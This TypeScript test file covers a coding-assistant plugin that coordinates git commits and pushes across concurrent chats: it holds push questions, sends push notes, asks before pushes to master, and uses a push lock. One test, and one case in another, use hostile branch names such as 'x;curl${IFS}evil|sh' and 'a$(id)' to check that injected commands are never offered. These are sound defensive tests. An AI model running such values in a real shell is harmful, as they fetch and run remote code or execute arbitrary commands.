import { expect, mock, test } from 'claude-code/testing'
import type { Engine } from 'claude-code/testing'
import type { On } from 'claude-code'
import { LIVE_MS, OLD_MS, STALE_LOCK_MS, encode, hold, pushSoon, waveNote } from './push-wave.ts'
import { turnOpen } from './turn-open.mts'
import { commitPushQ } from './push-guard.ts'
import { asText, field } from './narrow.mts'

const NOW = 10_000_000_000
const PROJ = `/home/.claude/projects/${encode('C:/work/app')}`
// The engine hands a hook the path as Windows spells it: compared without the drive and with forward slashes.
const n = (p: string): string => p.replaceAll('\\', '/').replace(/^[A-Za-z]:/u, '')
// The repo C:/work/app on branch `branch` with its upstream, `commits` not pushed (newest first, `age` ms old each), and
// `others` transcripts of other chats written `fresh` ms ago (one in a worktree folder), of which `ended` have ended their turn
// (what turn-open.mts reads from their tails). Files live in `files`.
type World = { cwd?: string; branch?: string; commits?: { hash: string; age: number; subject: string }[]; others?: number; fresh?: number; ended?: number; url?: string; files?: Map<string, string>; env?: Record<string, string> }
function world(on: On, o: World = {}) {
  const files = o.files ?? new Map<string, string>([['/work/app/.claude/worktrees/x/.git', 'gitdir: C:/work/app/.git/worktrees/x\n']])
  mock.env(on, { USERPROFILE: '/home', MAKARASTY_SCREEN: 'off', MAKARASTY_PACE: 'off', MAKARASTY_ASK_GUARD: 'off', MAKARASTY_PUSH_GUARD: 'off', ...o.env })
  mock.clock(on, { now: NOW })
  on('session.id', () => ({ value: 'me' }))
  on('session.cwd', () => ({ value: o.cwd ?? 'C:/work/app' }))
  on('session.messages', () => ({ value: [] }))
  on('fs.exists', (_$, e) => ({ value: files.has(n(e.path)) }))
  on('fs.read', (_$, e) => (files.has(n(e.path)) ? { value: files.get(n(e.path)) ?? '' } : { deny: 'ENOENT' }))
  on('fs.write', (_$, e) => { files.set(n(e.path), e.text); return { value: undefined } })
  on('fs.stat', (_$, e) => (n(e.path) === '/work/app/.git' || n(e.path) === '/work/app/.claude/worktrees/x/.git' ? { value: { kind: n(e.path).endsWith('x/.git') ? 'file' as const : 'dir' as const, size: 0, mtimeMs: 0, isLink: false } } : { deny: 'ENOENT' }))
  const entry = (name: string, kind: 'file' | 'dir', mtimeMs: number) => ({ name, kind, size: 1, mtimeMs, isLink: false })
  on('fs.list', (_$, e) => {
    if (n(e.path) === '/home/.claude/projects') return { value: [entry(encode('C:/work/app'), 'dir', 0), entry(`${encode('C:/work/app')}--claude-worktrees-x`, 'dir', 0), entry(encode('C:/work/other'), 'dir', 0)] }
    const fresh = NOW - (o.fresh ?? 1000)
    if (n(e.path) === PROJ) return { value: [entry('me.jsonl', 'file', NOW), entry('old.jsonl', 'file', NOW - LIVE_MS - 1), entry('me', 'dir', 0), ...((o.others ?? 0) > 0 ? [entry('a.jsonl', 'file', fresh)] : [])] }
    if (n(e.path) === `${PROJ}--claude-worktrees-x`) return { value: (o.others ?? 0) > 1 ? [entry('b.jsonl', 'file', fresh)] : [] }
    return { value: [entry('c.jsonl', 'file', NOW)] } // another repo's live chat: never counted
  })
  const done = (stdout: string, exitCode = 0) => ({ value: { exitCode, stdout, stderr: '', isStdoutTruncated: false, isStderrTruncated: false } })
  on('process.run', (_$, e) => {
    const a = e.argv.join(' ')
    if (/turn-tail\.mts$/u.test(e.argv[1] ?? '')) return done(`${e.argv.length - 2 - (o.ended ?? 0)}\n`)
    if (a.includes('get-url')) return o.url === undefined ? done('', 128) : done(`${o.url}
`)
    if (a.includes('--abbrev-ref HEAD @{u}')) return done(`${o.branch ?? 'feature'}\norigin/${o.branch ?? 'feature'}\n`)
    if (a.includes('@{u}..HEAD')) return done((o.commits ?? []).map((c) => `${c.hash}\t${Math.round((NOW - c.age) / 1000)}\t${c.subject}`).join('\n'))
    return done('')
  })
  on('tool.call', (_$, e) => (e.tool === 'AskUserQuestion' ? { result: { questions: e.questions, answers: {} } } : { result: 'ok' }))
  on('classic.Stop', () => ({}))
  return files
}
const ask = (question: string) => ({ tool: 'AskUserQuestion' as const, questions: [{ question, header: 'Push', multiSelect: false, options: [{ label: 'Да, пушь', description: '' }, { label: 'Нет', description: '' }] }] })
const box = (text: string, more: Record<string, unknown> = {}) => ({ tool: 'mcp__ccd_turn__wrap_up' as const, recap: 'Готово.', ask: text, actions: [{ label: 'Да' }], ...more })
const denied = (r: unknown): string => asText(field(r, 'deny'))
// The whole Stop chain of the plugin (gates.ts): what it sends back, or undefined.
const stop = async ($: Engine): Promise<string | undefined> => {
  const b = field(await $.classic.Stop({ stop_hook_active: false, session_id: 'me', transcript_path: '', last_assistant_message: '' }), 'block')
  return typeof b === 'string' ? b : undefined
}
const C1 = { hash: 'aaaaaaaa1111', age: 60_000, subject: 'fix(a): one' }, C2 = { hash: 'bbbbbbbb2222', age: 120_000, subject: 'feat(b): two (another chat)' }

test('the folder name of a cwd, as the app writes it', () => {
  expect(encode('C:\\Users\\mky\\Desktop\\LiveProjects\\5056_life_lines-app')).toBe('C--Users-mky-Desktop-LiveProjects-5056-life-lines-app')
  expect(encode('C:/work/app/.claude/worktrees/x')).toBe(`${encode('C:/work/app')}--claude-worktrees-x`)
})

test('which questions are about a commit or a push; a revert of a commit or a merge is not', () => {
  for (const q of ['Запушить 3 коммита в master?', 'Закоммитить локально, не пушить?', 'Коммитим и пушим?', 'Отправить на GitHub два коммита?', 'Commit and push the fix?', 'Should I commit these?'])
    expect([q, commitPushQ(q)]).toEqual([q, true])
  for (const q of ['Откатить коммит abc123?', 'Слить ветку Max в main?', 'Какой вариант лучше?', 'Включить push notifications?', 'Write the commit message in English?'])
    expect([q, commitPushQ(q)]).toEqual([q, false])
})

test('while another chat of this repo works (its own folder or a worktree), a push or commit question is held; alone, it is asked', async ($, on) => {
  const o: World = { others: 2 }
  world(on, o)
  const r = await $.tool.call(ask('Запушить 3 коммита в master?'))
  expect(denied(r)).toBe(hold(2, 'Ask the other questions again without it, if there are any.'))
  expect(denied(await $.tool.call(box('Закоммитить и запушить?')))).toContain('Call wrap_up again without the ask.')
  expect(denied(await $.tool.call(box('', { ask: undefined, actions: [{ action: 'commit' }] })))).toContain('2 other chats are working')
  expect(denied(await $.tool.call(ask('Какой вариант лучше?')))).toBe('')
  o.others = 0
  expect(denied(await $.tool.call(ask('Запушить 3 коммита в master?')))).toBe('')
  expect(denied(await $.tool.call(box('Закоммитить и запушить?')))).toBe('')
})

test('a chat in a worktree finds the main checkout and its neighbours through the .git file', async ($, on) => {
  world(on, { cwd: 'C:\\work\\app\\.claude\\worktrees\\x\\src', others: 1 })
  expect(denied(await $.tool.call(ask('Запушить в master?')))).toContain('1 other chat is working')
})

test('a chat whose transcript is older than 5 min, this chat itself and a chat of another repo do not hold it', async ($, on) => {
  world(on, { others: 1, fresh: LIVE_MS + 1 })
  expect(denied(await $.tool.call(ask('Запушить в master?')))).toBe('')
})

test('MAKARASTY_PUSH_WAVE=off asks as before', async ($, on) => {
  world(on, { others: 2, env: { MAKARASTY_PUSH_WAVE: 'off' } })
  expect(denied(await $.tool.call(ask('Запушить в master?')))).toBe('')
})

test('the last chat that committed is sent to push every unpushed commit, once per wave; one that did not commit is not', async ($, on) => {
  const files = world(on, { commits: [C1, C2] })
  expect(await stop($)).toBeUndefined() // no commit in this session yet
  await $.tool.call({ tool: 'Bash', command: 'git commit -m "fix(a): one" -- a.ts' })
  const note = await stop($)
  expect(note).toContain('this chat is the last one working')
  expect(note).toContain('- aaaaaaaa fix(a): one\n- bbbbbbbb feat(b): two (another chat)')
  expect(note).toContain('`git push origin feature`')
  expect(files.get('/work/app/.git/makarasty-push-wave')).toBe('aaaaaaaa1111')
  expect(await stop($)).toBeUndefined() // the same HEAD: the wave was already sent
})

// 2026-12-23: the Stop note came under a finished answer 263 times in 7 days, so the push is named on the commit itself [M142].
test('a commit says to push before the final answer where no word is needed; not on a new master, a subagent, a commit that pushes, or the switch', async ($, on) => {
  const o: World = { commits: [C1] }
  const files = world(on, o)
  const notes = async (more: Record<string, unknown> = {}): Promise<unknown> => field(await $.tool.call({ tool: 'Bash', command: 'git commit -m x -- a.ts', ...more }), 'context') ?? []
  expect(await notes()).toEqual([pushSoon('origin', 'feature')])
  expect(await notes({ command: 'git commit -m x -- a.ts && git push origin feature' })).not.toContain(pushSoon('origin', 'feature'))
  expect(await notes({ agentId: 'a1' })).toEqual([])
  o.branch = 'master'
  o.url = 'https://github.com/Owner/App.git'
  expect(await notes()).toEqual([])
  files.set('/home/.claude/makarasty/push-repos/github.com%2Fowner%2Fapp.json', '{}')
  expect(await notes()).toEqual([pushSoon('origin', 'master')])
  o.branch = 'x;rm'
  expect(await notes()).toEqual([])
})

test('MAKARASTY_PUSH_WAVE=off: a commit carries no push line', async ($, on) => {
  world(on, { commits: [C1], env: { MAKARASTY_PUSH_WAVE: 'off' } })
  expect(field(await $.tool.call({ tool: 'Bash', command: 'git commit -m x -- a.ts' }), 'context') ?? []).toEqual([])
})

test('a push to master is asked once, naming the commits', async ($, on) => {
  world(on, { branch: 'master', commits: [C1] })
  await $.tool.call({ tool: 'PowerShell', command: 'git commit -m x -- a.ts' })
  const note = await stop($)
  expect(note).toContain('A push to master needs the person\'s word: ask once with AskUserQuestion')
  expect(note).toContain('aaaaaaaa fix(a): one')
})

test('a push to master of a repository he already allowed is pushed now, not asked; a new one is asked once (push-repos.mts, 2026-12-11)', async ($, on) => {
  const files = world(on, { branch: 'master', commits: [C1], url: 'https://github.com/Owner/App.git' })
  await $.tool.call({ tool: 'PowerShell', command: 'git commit -m x -- a.ts' })
  expect(await stop($)).toContain('A push to master needs the person\x27s word')
  files.set('/home/.claude/makarasty/push-repos/github.com%2Fowner%2Fapp.json', '{}')
  files.delete('/work/app/.git/makarasty-push-wave')
  const note = await stop($)
  expect(note).toContain('Push them now with `git push origin master`')
  expect(note).toContain('master of a repository he already allowed pushes to needs no word')
  expect(note).not.toContain('needs the person\x27s word')
})

test('while other chats work, the chat that committed is not sent to push, unless the oldest unpushed commit is over 2 h old', async ($, on) => {
  const o: World = { others: 1, commits: [C1, C2] }
  world(on, o)
  await $.tool.call({ tool: 'Bash', command: 'git add a.ts && git commit -m x' })
  expect(await stop($)).toBeUndefined()
  o.commits = [C1, { ...C2, age: OLD_MS + 1 }]
  expect(await stop($)).toContain('over 2 h old')
})

test('on master with a commit over 2 h old while another chat works: the note says ask, and that ask reaches the person', async ($, on) => {
  world(on, { branch: 'master', others: 1, commits: [C1, { ...C2, age: OLD_MS + 1 }] })
  expect(denied(await $.tool.call(ask('Запушить 2 коммита в master?')))).toContain('1 other chat is working') // before the note: held
  await $.tool.call({ tool: 'Bash', command: 'git commit -m x -- a.ts' })
  const note = await stop($)
  expect(note).toContain('over 2 h old')
  expect(note).toContain('A push to master needs the person\'s word')
  expect(denied(await $.tool.call(ask('Запушить 2 коммита в master?')))).toBe('')
  expect(denied(await $.tool.call(box('Запушить 2 коммита в master?')))).toBe('')
})

const line = (o: Record<string, unknown>): string => JSON.stringify(o)
const user = line({ type: 'user', message: { role: 'user', content: 'сделай' } })
const tool = line({ type: 'assistant', message: { stop_reason: 'tool_use', content: [] } })
const result = line({ type: 'user', message: { role: 'user', content: [{ type: 'tool_result' }] } })
const end = line({ type: 'assistant', message: { stop_reason: 'end_turn', content: [] } })
const meta = [line({ type: 'system', subtype: 'stop_hook_summary' }), line({ type: 'custom-title', customTitle: '🔵 x' }), line({ type: 'cost-state' })]

test('a turn is open from a user entry until an assistant entry ends it; title and cost lines after the end change nothing', () => {
  expect(turnOpen([user, tool, result].join('\n'))).toBe(true)
  expect(turnOpen([user, tool, result, end, ...meta].join('\n'))).toBe(false)
  expect(turnOpen([`partial":"x"}`, end, line({ type: 'user', isMeta: true, message: {} })].join('\n'))).toBe(false)
  expect(turnOpen([end, user].join('\n'))).toBe(true)
  expect(turnOpen(meta.join('\n'))).toBe(true) // nothing to read: counted as working
})

test('12:00 chat B commits and ends its turn; 12:03 chat A commits and ends: A is the last one working and gets the push note', async ($, on) => {
  const o: World = { others: 1, ended: 1, fresh: 3 * 60_000, commits: [C1, C2] } // B's transcript was written 3 min ago, its turn closed
  world(on, o)
  await $.tool.call({ tool: 'Bash', command: 'git commit -m "fix(a): one" -- a.ts' })
  const note = await stop($)
  expect(note).toContain('this chat is the last one working')
  expect(note).toContain('bbbbbbbb feat(b): two (another chat)')
  expect(denied(await $.tool.call(ask('Запушить 2 коммита в feature?')))).toBe('') // no one holds the question either
})

test('nothing unpushed: no note', async ($, on) => {
  world(on, { commits: [] })
  await $.tool.call({ tool: 'Bash', command: 'git commit -m x' })
  expect(await stop($)).toBeUndefined()
})

test('a push runs under a short lock: another chat\'s fresh lock holds it, a stale one does not, and the lock is let go after', async ($, on) => {
  const files = new Map<string, string>([['/work/app/.git/makarasty-push.lock', `other\t${NOW - 5000}`]])
  world(on, { files })
  expect(denied(await $.tool.call({ tool: 'Bash', command: 'git push origin feature' }))).toContain('another chat started a push of this repo 5 s ago')
  files.set('/work/app/.git/makarasty-push.lock', `other\t${NOW - STALE_LOCK_MS - 1}`)
  expect(denied(await $.tool.call({ tool: 'Bash', command: 'git push origin feature' }))).toBe('')
  expect(files.get('/work/app/.git/makarasty-push.lock')).toBe('')
  expect(denied(await $.tool.call({ tool: 'Bash', command: 'git status' }))).toBe('')
})

test('a branch name a shell would run is never offered as a push command', () => {
  const commits = [{ hash: 'abcdef123456', at: 0, subject: 's' }]
  for (const b of ['x;curl${IFS}evil|sh', 'a$(id)', 'a&&b', "a'b"]) expect(waveNote(b, `origin/${b}`, commits, 0)).not.toContain('`git push')
  expect(waveNote('фича/x-1.2', 'origin/фича/x-1.2', commits, 0)).toContain('`git push origin фича/x-1.2`')
})
